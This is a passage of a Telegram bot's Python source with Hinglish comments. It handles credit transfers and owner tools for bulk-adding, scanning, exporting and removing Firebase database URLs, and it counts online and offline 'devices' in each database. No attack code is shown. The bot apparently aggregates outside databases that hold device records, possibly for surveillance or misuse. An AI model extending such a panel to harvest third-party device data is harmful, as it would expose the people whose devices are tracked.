        f"{em(EMOJI_STAR, '👤')} Target User: <code>{target_uid}</code>\n"
        f"{em(EMOJI_MONEY, '💰')} Your Credits: <b>{current_credits}</b>\n"
        f"{em(EMOJI_ROCKET, '📤')} Max Transfer (Half): <b>{half}</b>\n\n"
        f"Kitne credits transfer karne hain? (Max {half})",
        reply_markup=kb([(f"{sc('cancel')}", "user:home")]),
        parse_mode="HTML"
    )

@R.message(S.transfer_credits_amount)
async def user_transfer_amount(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id

    try:
        amount = int(msg.text.strip())
        if amount <= 0: raise ValueError
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid positive number bhejo:", parse_mode="HTML")
        return

    fsmd = await state.get_data()
    target_uid = fsmd.get("transfer_target")

    current_credits = get_user_credits(uid, d)
    max_transfer = current_credits // 2

    if amount > max_transfer:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Aap sirf {max_transfer} credits transfer kar sakte hain! (Half of {current_credits})", parse_mode="HTML")
        return

    if not deduct_credits(uid, amount, d):
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Insufficient credits!", parse_mode="HTML")
        return

    add_credits(target_uid, amount, d)
    save(d)

    await state.clear()

    try:
        await msg.bot.send_message(
            target_uid,
            f"{em(EMOJI_MONEY, '💸')} <b>Credits Received!</b>\n\n"
            f"{em(EMOJI_STAR, '👤')} Received from: <code>{uid}</code>\n"
            f"{em(EMOJI_MONEY, '💰')} Amount: <b>{amount}</b> credits\n"
            f"{em(EMOJI_MONEY, '💳')} New Balance: <b>{get_user_credits(target_uid, d)}</b>",
            parse_mode="HTML"
        )
    except: pass

    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Transfer Successful!</b>\n\n"
        f"{em(EMOJI_STAR, '👤')} To: <code>{target_uid}</code>\n"
        f"{em(EMOJI_MONEY, '💰')} Amount: <b>{amount}</b> credits\n"
        f"{em(EMOJI_MONEY, '💳')} Your Balance: <b>{get_user_credits(uid, d)}</b>",
        reply_markup=kb([(f"{sc('home')}", "user:home")]),
        parse_mode="HTML"
    )

    log_activity(d, "credit_transfer", uid, f"Transferred {amount} credits to {target_uid}")

@R.callback_query(F.data.in_({"owner:home", "owner:refresh"}))
async def owner_home(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    # NOTE (ADDED): "refresh" used to silently re-scan every firebase/device
    # (can take ~1 min with many firebases) with zero feedback. Now it shows
    # a LIVE animated progress message while scanning, then replaces it with
    # the panel once done — never looks frozen.
    if cq.data == "owner:refresh" and d.get("firebases"):
        progress_msg = await cq.message.answer(f"{em(EMOJI_GEAR, '🔄')} <b>Starting scan...</b>", parse_mode="HTML")
        progress_cb = make_scan_progress_editor(progress_msg, "Refreshing")
        await get_all_online_devices(d, progress_cb=progress_cb)
        try:
            await progress_msg.delete()
        except Exception:
            pass
        d = load()
    try:
        await cq.message.edit_text(owner_panel_text(d), reply_markup=owner_kb(d), parse_mode="HTML")
        LIVE_PANEL_MESSAGES[cq.from_user.id] = cq.message.message_id  # keep tracking for auto-refresh
    except TelegramBadRequest:
        pass

@R.callback_query(F.data.startswith("owner:fb:menu"))
async def owner_fb_menu(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner only!", show_alert=True)
        return
    await state.clear()
    
    parts = cq.data.split(":")
    page = int(parts[3]) if len(parts) > 3 else 0

    await cq.message.edit_text(
        f"{em(EMOJI_FIRE, '🔥')} <b>Firebase Manager</b>\n\nTotal: <b>{len(d.get('firebases', []))}</b> firebase(s)",
        reply_markup=fb_menu_kb(d, page),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:fb:add")
async def owner_fb_add_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.add_firebase)
    await cq.message.edit_text(
        f"{em(EMOJI_FIRE, '🔥')} <b>Smart Add Firebase</b>\n\n"
        f"Ek ya ek saath MULTIPLE Firebase URLs paste karo (clipboard se bhi):\n"
        f"<i>Format: Label | URL\nExample: MyApp | https://myapp.firebaseio.com</i>",
        reply_markup=kb([(f"{sc('cancel')}", "owner:fb:menu:0")]),
        parse_mode="HTML"
    )

@R.message(S.add_firebase)
async def owner_fb_add_done(msg: Message, state: FSMContext):
    # NOTE (UPGRADED): this now runs through the same SMART validation engine
    # as the .txt flow — so pasting ONE url OR MANY urls (clipboard paste)
    # both work here, each checked in parallel with live progress & 3x retry,
    # instead of the old code which only ever handled exactly one URL.
    d = load()
    uid = msg.from_user.id
    if not is_owner(uid, d):
        await state.clear()
        return
    # SMART: yahan agar .txt file bhej di gayi ho to bhi URL check chal jaaye
    # (pehle msg.text None hone se handler crash ho jaata tha).
    if not (msg.text or msg.caption):
        if msg.document and (msg.document.file_name or "").lower().endswith(".txt"):
            await owner_fb_add_file_done(msg, state)
            return
        await msg.answer(
            f"{em(EMOJI_CROSS, '❌')} URLs paste karo (ya <code>.txt</code> file bhejo).",
            parse_mode="HTML")
        return
    text = (msg.text or msg.caption).strip()
    wait = await msg.answer(f"{em(EMOJI_WARNING, '⏳')} <b>Scanning & testing 3x (parallel)...</b>", parse_mode="HTML")
    progress_cb = make_live_progress_editor(wait, "Smart Add")
    result = await safe_bulk_add(wait, text, d, uid, progress_cb)
    await state.clear()
    if result is None:
        return
    if result["total_found"] == 0:
        await wait.edit_text(
            f"{em(EMOJI_CROSS, '❌')} Koi valid Firebase URL text mein nahi mila. "
            f"Format: <code>Label | https://myapp.firebaseio.com</code>",
            reply_markup=fb_menu_kb(load()), parse_mode="HTML")
        return
    await wait.edit_text(format_smart_add_report(result), reply_markup=fb_menu_kb(load()), parse_mode="HTML")
    if result["added"]:
        await flash_emoji(msg.bot, msg.chat.id, "🔥")
    return

    # --- unreachable legacy single-URL code kept below for reference only ---
    if "|" in text:
        parts = text.split("|", 1)
        label = parts[0].strip()
        url = parts[1].strip()
    else:
        url = text
        label = url.replace("https://", "").split(".")[0][:20]
    if not url.startswith("http"):
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} URL must start with https://. Dobara bhejo:", parse_mode="HTML")
        return
    url = url.rstrip("/")
    fbs = d.get("firebases", [])
    if any(fb["url"] == url for fb in fbs):
        await state.clear()
        await msg.answer(f"{em(EMOJI_WARNING, '⚠️')} Already added!", reply_markup=fb_menu_kb(d), parse_mode="HTML")
        return
    fb_id = str(int(time.time()))
    fbs.append({"id": fb_id, "url": url, "label": label, "added_at": int(time.time())})
    d["firebases"] = fbs
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Firebase Added!</b>\n\n{em(EMOJI_STAR, '🏷')} {label}\n{em(EMOJI_GEAR, '🔗')} <code>{url}</code>",
        reply_markup=fb_menu_kb(load()),
        parse_mode="HTML"
    )

# ================================================================
# 🟢 ADD FIREBASE 200 OK — naya section (purane flow ko chhua nahi gaya)
#    Rule: sirf HTTP 200 wali URL add hoti hai — device 0 ho, ya saare
#    devices offline hon, farq nahi padta. 200 = add.
#    Iske andar DO smart options:
#      1) Clipboard / text paste  → smart URL detector (extra text hataata hai)
#      2) .txt file upload        → wahi smart detector file par
# ================================================================
def fb_200_menu_text() -> str:
    return (
        f"{em(EMOJI_FIRE, '🔥')} <b>ADD FIREBASE 200 OK</b>\n\n"
        f"{em(EMOJI_CHECK, '🟢')} <b>Rule:</b> jis URL ka response <b>200 OK</b> aayega "
        f"wo add ho jaayegi — chahe usme <b>0 device</b> ho ya saare device "
        f"<b>offline</b> hon. Sirf status code dekha jaata hai.\n\n"
        f"{em(EMOJI_ROCKET, '⚡')} <b>Do Smart Options:</b>\n"
        f"• <b>Smart Clipboard Add</b> — URL ke aage/peeche ka faltu text "
        f"(label, emoji, json, HTML) hata kar sirf URL nikala jaata hai\n"
        f"• <b>Smart TXT File Add</b> — poori .txt file se saare URLs "
        f"auto-detect hote hain\n\n"
        f"{em(EMOJI_STAR, '📊')} Kaam <b>5 parallel lanes</b> mein background "
        f"divide hota hai, chat mein LIVE update ek hi message rehta hai."
    )

def fb_200_menu_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [btn("📋 sᴍᴀʀᴛ ᴄʟɪᴘʙᴏᴀʀᴅ ᴀᴅᴅ", "owner:fb:add200:text", EMOJI_CHECK, "📋")],
        [btn("📄 sᴍᴀʀᴛ ᴛxᴛ ғɪʟᴇ ᴀᴅᴅ", "owner:fb:add200:file", EMOJI_CHECK, "📄")],
        [btn("ʙᴀᴄᴋ", "owner:fb:menu:0", EMOJI_GEAR, "🔙")],
    ])

@R.callback_query(F.data == "owner:fb:add200")
async def owner_fb_add200_menu(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.clear()
    await cq.message.edit_text(fb_200_menu_text(), reply_markup=fb_200_menu_kb(), parse_mode="HTML")
    await cq.answer()

@R.callback_query(F.data == "owner:fb:add200:text")
async def owner_fb_add200_text_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.add_fb_200)
    await cq.message.edit_text(
        f"{em(EMOJI_FIRE, '🔥')} <b>Smart Clipboard Add — 200 OK</b>\n\n"
        f"Clipboard se <b>jitne bhi URLs</b> chahe paste kar do (ek line, "
        f"multi-line, ya beech mein faltu text) — smart detector sirf "
        f"Firebase URLs nikaal lega.\n\n"
        f"<b>Supported:</b>\n"
        f"• <code>{font_monospace('https://myapp.firebaseio.com')}</code>\n"
        f"• <code>{font_monospace('https://x-default-rtdb.asia-southeast1.firebasedatabase.app')}</code>\n"
        f"• <code>{font_monospace('MyApp | https://myapp.firebaseio.com')}</code>\n"
        f"• JSON / HTML / plain text ke andar chhupe URLs bhi\n\n"
        f"{em(EMOJI_CHECK, '🟢')} 200 OK mile = add (0 device / all offline bhi).",
        reply_markup=kb([(f"{sc('cancel')}", "owner:fb:add200")]),
        parse_mode="HTML"
    )
    await cq.answer()

@R.callback_query(F.data == "owner:fb:add200:file")
async def owner_fb_add200_file_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.add_fb_200_file)
    await cq.message.edit_text(
        f"{em(EMOJI_FIRE, '🔥')} <b>Smart TXT File Add — 200 OK</b>\n\n"
        f"Ek <code>.txt</code> file bhejo. File ke andar kuch bhi ho — plain "
        f"URLs, <code>Label | URL</code>, JSON, HTML, extra text — "
        f"<b>smart URL detector</b> saare Firebase URLs nikaal lega.\n\n"
        f"{em(EMOJI_CHECK, '🟢')} Har URL par sirf <b>HTTP 200</b> check hota "
        f"hai. 0 device ya saare offline hone par bhi URL add ho jaayegi.\n"
        f"{em(EMOJI_ROCKET, '⚡')} 5 lanes mein parallel, live progress ke saath.\n"
        f"<i>Duplicate URLs auto-skip.</i>",
        reply_markup=kb([(f"{sc('cancel')}", "owner:fb:add200")]),
        parse_mode="HTML"
    )
    await cq.answer()

@R.message(S.add_fb_200)
async def owner_fb_add200_text_done(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    if not is_owner(uid, d):
        await state.clear()
        return
    # SMART: is state mein agar user galti se .txt file bhej de to bhi kaam
    # kare — wahi 200-OK engine chal jaata hai, koi error nahi.
    if msg.document and (msg.document.file_name or "").lower().endswith(".txt"):
        await owner_fb_add200_file_done(msg, state)
        return
    if msg.document:
        await msg.answer(
            f"{em(EMOJI_CROSS, '❌')} Sirf <code>.txt</code> file chalegi, "
            f"ya seedha text/URLs paste karo.", parse_mode="HTML")
        return
    text = (msg.text or msg.caption or "").strip()
    if not text:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Koi text nahi mila — URLs paste karo.", parse_mode="HTML")
        return
    wait = await msg.answer(
        f"{em(EMOJI_WARNING, '⏳')} <b>Scanning (200 OK mode, 5 lanes)...</b>",
        parse_mode="HTML")
    progress_cb = make_live_progress_editor(wait, "Add 200 OK", mode="200")
    result = await safe_bulk_add(wait, text, d, uid, progress_cb, mode="200")
    await state.clear()
    if result is None:
        return
    if result["total_found"] == 0:
        await wait.edit_text(
            f"{em(EMOJI_CROSS, '❌')} Text mein koi Firebase URL nahi mila.\n"
            f"Example: <code>https://myapp.firebaseio.com</code>",
            reply_markup=fb_200_menu_kb(), parse_mode="HTML")
        return
    await wait.edit_text(format_smart_add_report(result),
                         reply_markup=fb_menu_kb(load()), parse_mode="HTML")
    if result["added"]:
        await flash_emoji(msg.bot, msg.chat.id, "🔥")

@R.message(S.add_fb_200_file, F.document)
async def owner_fb_add200_file_done(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    if not is_owner(uid, d):
        await state.clear()
        return
    doc = msg.document
    if not (doc.file_name or "").lower().endswith(".txt"):
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Sirf <code>.txt</code> file bhejiyega!",
                         parse_mode="HTML")
        return
    file_info = await msg.bot.get_file(doc.file_id)
    downloaded = await msg.bot.download_file(file_info.file_path)
    content = downloaded.read().decode("utf-8", errors="ignore")

    wait = await msg.answer(
        f"{em(EMOJI_WARNING, '⏳')} <b>Scanning TXT (200 OK mode, 5 lanes)...</b>",
        parse_mode="HTML")
    progress_cb = make_live_progress_editor(wait, "Add 200 OK — TXT", mode="200")
    result = await safe_bulk_add(wait, content, d, uid, progress_cb, mode="200")
    await state.clear()
    if result is None:
        return
    if result["total_found"] == 0:
        await wait.edit_text(
            f"{em(EMOJI_CROSS, '❌')} File mein koi Firebase URL nahi mila.",
            reply_markup=fb_200_menu_kb(), parse_mode="HTML")
        return
    await wait.edit_text(format_smart_add_report(result),
                         reply_markup=fb_menu_kb(load()), parse_mode="HTML")
    if result["added"]:
        await flash_emoji(msg.bot, msg.chat.id, "🔥")

@R.message(S.add_fb_200_file)
async def owner_fb_add200_file_invalid(msg: Message, state: FSMContext):
    # SMART: file ki jagah text paste kar diya to bhi chalega (wahi engine).
    if msg.text and msg.text.strip():
        await owner_fb_add200_text_done(msg, state)
        return
    await msg.answer(
        f"{em(EMOJI_CROSS, '❌')} Kripya ek valid <code>.txt</code> document upload karein!",
        parse_mode="HTML")

@R.callback_query(F.data == "owner:fb:add_file")
async def owner_fb_add_file_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.add_firebase_file)
    await cq.message.edit_text(
        f"{em(EMOJI_FIRE, '🔥')} <b>Bulk Add Firebase via TXT File</b>\n\n"
        f"Aap ek `.txt` file upload karein jisme Firebase URLs hon — ya seedha "
        f"clipboard se URLs copy-paste bhi kar sakte hain, dono chalega.\n\n"
        f"<b>Supported File Formats:</b>\n"
        f"• <code>{font_monospace('https://myapp.firebaseio.com')}</code>\n"
        f"• <code>{font_monospace('Label | https://myapp.firebaseio.com')}</code>\n\n"
        f"{em(EMOJI_ROCKET, '⚡')} Har URL PARALLEL mein, live progress ke saath, "
        f"3x retry se check hoga — sirf valid+online wale hi add honge. "
        f"Fail wali URLs ko ek aakhri round mein dobara try kiya jaayega.\n"
        f"<i>Duplicate URLs auto-skip ho jayenge!</i>",
        reply_markup=kb([(f"{sc('cancel')}", "owner:fb:menu:0")]),
        parse_mode="HTML"
    )

@R.message(S.add_firebase_file, F.document)
async def owner_fb_add_file_done(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return

    doc = msg.document
    if not (doc.file_name or "").lower().endswith('.txt'):
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Sirf `.txt` file bhejiyega!", parse_mode="HTML")
        return

    file_info = await msg.bot.get_file(doc.file_id)
    downloaded_file = await msg.bot.download_file(file_info.file_path)
    content = downloaded_file.read().decode('utf-8', errors='ignore')

    wait = await msg.answer(f"{em(EMOJI_WARNING, '⏳')} <b>Scanning & testing 3x (parallel)...</b>", parse_mode="HTML")
    progress_cb = make_live_progress_editor(wait, "Bulk TXT Scan")
    result = await safe_bulk_add(wait, content, d, msg.from_user.id, progress_cb)
    await state.clear()
    if result is None:
        return
    await wait.edit_text(format_smart_add_report(result), reply_markup=fb_menu_kb(load()), parse_mode="HTML")
    if result["added"]:
        await flash_emoji(msg.bot, msg.chat.id, "🔥")
    return

    # --- unreachable legacy code kept below for reference only ---
    lines = content.splitlines()
    fbs = d.get("firebases", [])
    existing_urls = {fb["url"].rstrip("/") for fb in fbs}

    added_count = 0
    skipped_count = 0
    processed_in_file = set()

    for line in lines:
        line = line.strip()
        if not line:
            continue

        if "|" in line:
            parts = line.split("|", 1)
            label = parts[0].strip()
            url = parts[1].strip()
        else:
            url = line
            label = url.replace("https://", "").replace("http://", "").split(".")[0][:20]

        if not (url.startswith("http://") or url.startswith("https://")):
            continue

        url = url.rstrip("/")

        if url in existing_urls or url in processed_in_file:
            skipped_count += 1
            continue

        processed_in_file.add(url)
        existing_urls.add(url)
        fb_id = str(int(time.time() * 1000) + random.randint(100, 999))
        fbs.append({
            "id": fb_id,
            "url": url,
            "label": label,
            "added_at": int(time.time())
        })
        added_count += 1

    d["firebases"] = fbs
    save(d)
    await state.clear()

    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Firebase TXT Processed!</b>\n\n"
        f"{em(EMOJI_FIRE, '🔥')} Successfully Added : <b>{added_count}</b>\n"
        f"{em(EMOJI_WARNING, '⚠️')} Skipped (Duplicates) : <b>{skipped_count}</b>\n"
        f"{em(EMOJI_STAR, '📊')} Total Firebase DBs  : <b>{len(fbs)}</b>",
        reply_markup=fb_menu_kb(load()),
        parse_mode="HTML"
    )

@R.message(S.add_firebase_file)
async def owner_fb_add_file_invalid(msg: Message, state: FSMContext):
    # NOTE (FIX): is state ka pehla message khud kehta hai "clipboard se URLs
    # copy-paste bhi kar sakte hain" — lekin text bhejne par pehle sirf error
    # aata tha. Ab text/caption bhejne par bhi wahi bulk engine chalta hai.
    if (msg.text or msg.caption or "").strip():
        await owner_fb_add_done(msg, state)
        return
    await msg.answer(f"{em(EMOJI_CROSS, '❌')} Kripya ek valid `.txt` document file upload karein!", parse_mode="HTML")

async def flash_emoji(bot: Bot, chat_id: int, emoji: str = "🔥", delay: float = 1.2):
    """Sends a standalone emoji (like the old script's 🔥 flourish on success),
    then auto-deletes it shortly after — a quick visual 'pop' animation."""
    try:
        sent = await bot.send_message(chat_id, emoji)
        schedule_auto_delete(bot, sent.chat.id, sent.message_id, delay=delay)
    except Exception as e:
        log.warning(f"flash_emoji failed: {e}")

@R.callback_query(F.data == "owner:fb:export")
async def owner_fb_export(cq: CallbackQuery, state: FSMContext):
    # NOTE (FIXED): answer the callback FIRST so Telegram's loading spinner on
    # the button doesn't time out while the file is being built, and send via
    # bot.send_document(chat_id, ...) directly (more reliable than
    # message.answer_document in some aiogram/Bot-API edge cases), wrapped in
    # try/except so a failure is reported instead of the button looking "dead".
    await cq.answer("⏳ Exporting...")
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    fbs = d.get("firebases", [])
    if not fbs:
        await cq.message.answer(f"{em(EMOJI_WARNING, '⚠️')} Koi firebase nahi hai export karne ke liye!", parse_mode="HTML")
        return
    try:
        lines = []
        for fb in fbs:
            label = fb.get("label", "")
            lines.append(f"{label} | {fb['url']}" if label else fb["url"])
        content = "\n".join(lines)
        file_bytes = content.encode("utf-8")
        doc = BufferedInputFile(file_bytes, filename=f"firebases_export_{int(time.time())}.txt")
        await cq.bot.send_document(
            cq.message.chat.id,
            document=doc,
            caption=f"{em(EMOJI_CHECK, '📤')} <b>Export complete!</b>\n\n{em(EMOJI_FIRE, '🔥')} Total: <b>{len(fbs)}</b> firebase URLs",
            parse_mode="HTML"
        )
        await flash_emoji(cq.bot, cq.message.chat.id, "📤")
    except Exception as e:
        log.error(f"Export failed: {e}")
        await cq.message.answer(f"{em(EMOJI_CROSS, '❌')} Export failed: <code>{esc(str(e)[:150])}</code>", parse_mode="HTML")

@R.callback_query(F.data == "owner:fb:full_report")
async def owner_fb_full_report(cq: CallbackQuery, state: FSMContext):
    """Serves the report cached by the background scanner (refreshed every
    ~1 min) instantly — online/offline/total for EVERY firebase in one file,
    always reasonably up to date without re-scanning on click."""
    await cq.answer("⏳ Preparing...")
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    content = CACHED_FULL_REPORT or "No scan data yet — scanner is still warming up, try again in a minute."
    try:
        doc = BufferedInputFile(content.encode("utf-8"), filename=f"full_firebase_report_{int(time.time())}.txt")
        await cq.bot.send_document(
            cq.message.chat.id, document=doc,
            caption=f"{em(EMOJI_CHECK, '📊')} <b>Full Report</b> — updates every ~1 min automatically",
            parse_mode="HTML"
        )
    except Exception as e:
        log.error(f"full_report failed: {e}")
        await cq.message.answer(f"{em(EMOJI_CROSS, '❌')} Failed: <code>{esc(str(e)[:150])}</code>", parse_mode="HTML")

@R.callback_query(F.data.startswith("owner:fb:detail:"))
async def owner_fb_detail(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    parts = cq.data.split(":")
    fb_id, page = parts[3], int(parts[4])
    fbs = d.get("firebases", [])
    fb = next((x for x in fbs if x["id"] == fb_id), None)
    if not fb:
        await cq.answer("Not found!", show_alert=True)
        return

    # CACHED_DEVICES only ever holds devices that passed device_is_online(),
    # so a live count of entries for this fb_id IS the online count. Total
    # device count comes from what was recorded when the firebase was added
    # (fb["total"]), and offline = total - online.
    online_n = len([dev for dev in CACHED_DEVICES if dev.get("fb_id") == fb_id])
    total_n = fb.get("total", 0) or online_n
    offline_n = max(0, total_n - online_n)

    added_dt = datetime.fromtimestamp(fb.get("added_at", 0)).strftime("%Y-%m-%d %H:%M") if fb.get("added_at") else "—"
    last_scan = FB_DEVICE_COUNTS.get(fb_id, {}).get("last_update")
    last_scan_str = datetime.fromtimestamp(last_scan).strftime("%Y-%m-%d %H:%M") if last_scan else "—"

    text = (
        f"{em(EMOJI_FIRE, '🔥')} <b>Firebase Detail</b>\n\n"
        f"{em(EMOJI_STAR, '🏷')} Label : <b>{esc(fb.get('label', '—'))}</b>\n"
        f"{em(EMOJI_GEAR, '🔗')} URL   : <code>{esc(fb['url'])}</code>\n"
        f"{em(EMOJI_CHECK, '🟢')} Online  : <b>{online_n}</b>\n"
        f"{em(EMOJI_CROSS, '🔴')} Offline : <b>{offline_n}</b>\n"
        f"{em(EMOJI_STAR, '📊')} Total Devices (at add-time) : <b>{total_n}</b>\n"
        f"{em(EMOJI_GEAR, '🔄')} Last Scanned : {last_scan_str}\n"
        f"{em(EMOJI_GEAR, '📅')} Added : {added_dt}"
    )
    # ADDED: 200-OK mode se add hui URL par ek extra line (baaki sab same).
    if fb.get("add_mode") == "200_ok":
        text += (f"\n{em(EMOJI_CHECK, '📶')} Added via : "
                 f"<b>200 OK mode</b> (status {fb.get('status_code', 200)})")
    await cq.message.edit_text(
        text,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("📥 ᴅᴏᴡɴʟᴏᴀᴅ ʀᴇᴘᴏʀᴛ (.ᴛxᴛ)", f"owner:fb:report:{fb_id}:{page}", EMOJI_GEAR, "📥")],
            [btn("ʙᴀᴄᴋ", f"owner:fb:menu:{page}", EMOJI_GEAR, "🔙")]
        ]),
        parse_mode="HTML"
    )
    await cq.answer()

@R.callback_query(F.data.startswith("owner:fb:report:"))
async def owner_fb_report(cq: CallbackQuery, state: FSMContext):
    """Single-firebase full report, downloaded as its own .txt file."""
    await cq.answer("⏳ Preparing report...")
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    parts = cq.data.split(":")
    fb_id, page = parts[3], int(parts[4])
    fbs = d.get("firebases", [])
    fb = next((x for x in fbs if x["id"] == fb_id), None)
    if not fb:
        await cq.answer("Not found!", show_alert=True)
        return
    try:
        online_n = len([dev for dev in CACHED_DEVICES if dev.get("fb_id") == fb_id])
        total_n = fb.get("total", 0) or online_n
        offline_n = max(0, total_n - online_n)
        added_dt = datetime.fromtimestamp(fb.get("added_at", 0)).strftime("%Y-%m-%d %H:%M") if fb.get("added_at") else "—"
        last_scan = FB_DEVICE_COUNTS.get(fb_id, {}).get("last_update")
        last_scan_str = datetime.fromtimestamp(last_scan).strftime("%Y-%m-%d %H:%M") if last_scan else "—"

        report_lines = [
            "=== FIREBASE REPORT ===",
            f"Label: {fb.get('label', '—')}",
            f"URL: {fb['url']}",
            f"Online devices: {online_n}",
            f"Offline devices: {offline_n}",
            f"Total devices (at add-time): {total_n}",
            f"Last scanned: {last_scan_str}",
            f"Added: {added_dt}",
            f"Add mode: {fb.get('add_mode', 'online')}"
            + (f" (HTTP {fb.get('status_code')})" if fb.get("add_mode") == "200_ok" else ""),
            "",
            "--- DB Overview (at add-time) ---",
        ]
        for k, v in (fb.get("db_overview") or {}).items():
            report_lines.append(f"{k}: {v}")
        content = "\n".join(report_lines)
        doc = BufferedInputFile(content.encode("utf-8"), filename=f"fb_report_{fb.get('label', fb_id)}_{int(time.time())}.txt")
        await cq.bot.send_document(cq.message.chat.id, document=doc,
                                    caption=f"{em(EMOJI_CHECK, '📥')} Report ready for <b>{esc(fb.get('label', '—'))}</b>",
                                    parse_mode="HTML")
    except Exception as e:
        log.error(f"fb report failed: {e}")
        await cq.message.answer(f"{em(EMOJI_CROSS, '❌')} Report failed: <code>{esc(str(e)[:150])}</code>", parse_mode="HTML")

@R.callback_query(F.data.startswith("owner:fb:del:"))
async def owner_fb_del(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    parts = cq.data.split(":")
    fb_id = parts[3]
    page = int(parts[4]) if len(parts) > 4 else 0

    d["firebases"] = [fb for fb in d["firebases"] if fb["id"] != fb_id]
    save(d)
    global CACHED_DEVICES, FB_DEVICE_COUNTS
    CACHED_DEVICES = [dev for dev in CACHED_DEVICES if dev.get("fb_id") != fb_id]
    FB_DEVICE_COUNTS.pop(fb_id, None)
    await cq.answer("🗑 Removed!")
    d = load()
    await cq.message.edit_text(
        f"{em(EMOJI_FIRE, '🔥')} <b>Firebase Manager</b>\n\nTotal: <b>{len(d['firebases'])}</b>",
        reply_markup=fb_menu_kb(d, page),
        parse_mode="HTML"
    )

# ================================================================
# 🗑️ REMOVE CONTROL — bulk firebase removal (Manage Firebase ke andar)
#    Sab kuch REUSE karta hai:
#      • fb_check_status_200()  -> existing 200-OK checker (status + online)
#      • load() / save()        -> existing storage (JSON, d["firebases"])
#      • CACHED_DEVICES / FB_DEVICE_COUNTS -> existing caches (owner_fb_del
#                                  jaisa hi cleanup)
#      • bulk_add_begin/end()   -> existing scanner-pause helper
#      • btn() / cbtn()         -> existing colour system (red = danger)
#      • sc()                   -> existing premium small-caps font
# ================================================================
FB_REMOVE_MODES = {
    "all": {
        "desc": "All Firebases (Working + Dead)",
        "note": ("Har firebase hata dega — chahe zinda ho ya mara hua."),
        "note2": ("Koi checker nahi chalega, isliye ye sabse fast hai. Rule: dubara sochke dabao."),
    },
    "dead": {
        "desc": "Only Dead Firebases (No 200 OK)",
        "note": ("Sirf woh firebase hata dega jo 3 baar check karne par bhi 200 OK nahi dete."),
        "note2": ("Network error bhi fail gina jaata hai (3 fail = dead). Zinda firebase safe rehta hai."),
    },
    "zero": {
        "desc": "Only 200 OK + 0 Device",
        "note": ("Sirf woh firebase hata dega jo 200 OK de raha hai par usme 0 device hai."),
        "note2": ("Bade DB (3000+ entries) ka device count load nahi hota, isliye woh safe rahenge."),
    },
}

FB_REMOVE_GUIDE = (
    "🗑️ <b>Rᴇᴍᴏᴠᴇ Aʟʟ</b> — " + ("Har firebase hata dega (zinda + mara). Sabse fast, koi check nahi.") + "\n\n"
    "💀 <b>Rᴇᴍᴏᴠᴇ Dᴇᴀᴅ Oɴʟʏ</b> — "
    + ("Sirf 3 baar check ke baad bhi 200 OK na dene wale hatenge. Zinda safe.") + "\n\n"
    "📵 <b>Rᴇᴍᴏᴠᴇ 0 Dᴇᴠɪᴄᴇ</b> — "
    + ("Sirf 200 OK + 0 device wale hatenge. Bade DB (3000+) safe rehte hain.")
)

FB_REMOVE_CHUNK = 55   # ek saath 55 firebase, phir agle 55 (RAM safe)
FB_REMOVE_LANES = 55   # 55 parallel lanes — chunk ke barabar, isliye
                       # HAR lane ko kaam milta hai (koi idle line nahi)


async def check_firebase_with_retry(fb_url: str, retries: int = 3,
                                    lanes: dict = None, lane: int = None) -> tuple:
    """Existing fb_check_status_200() ko 3 attempts tak retry karta hai.

    Return: ("alive"|"dead", {"url","status","online","total"})
    Koi bhi attempt 200 de -> alive. Teeno fail (network error bhi fail
    count hota hai) -> dead.
    lanes/lane (optional): live lane progress — lanes[lane] me current state.
    """
    info = {"url": fb_url, "status": 0, "online": 0, "total": 0}

    def _lane(state, pct):
        if lanes is None or lane is None:
            return
        try:
            lanes[lane] = {"url": fb_url, "pct": int(pct), "state": state}
        except Exception:
            pass

    for attempt in range(retries):
        _lane("run", attempt * 100 // retries)
        try:
            r = await fb_check_status_200(fb_url)
            info["status"] = r.get("status", 0) or 0
            info["online"] = r.get("online", 0) or 0
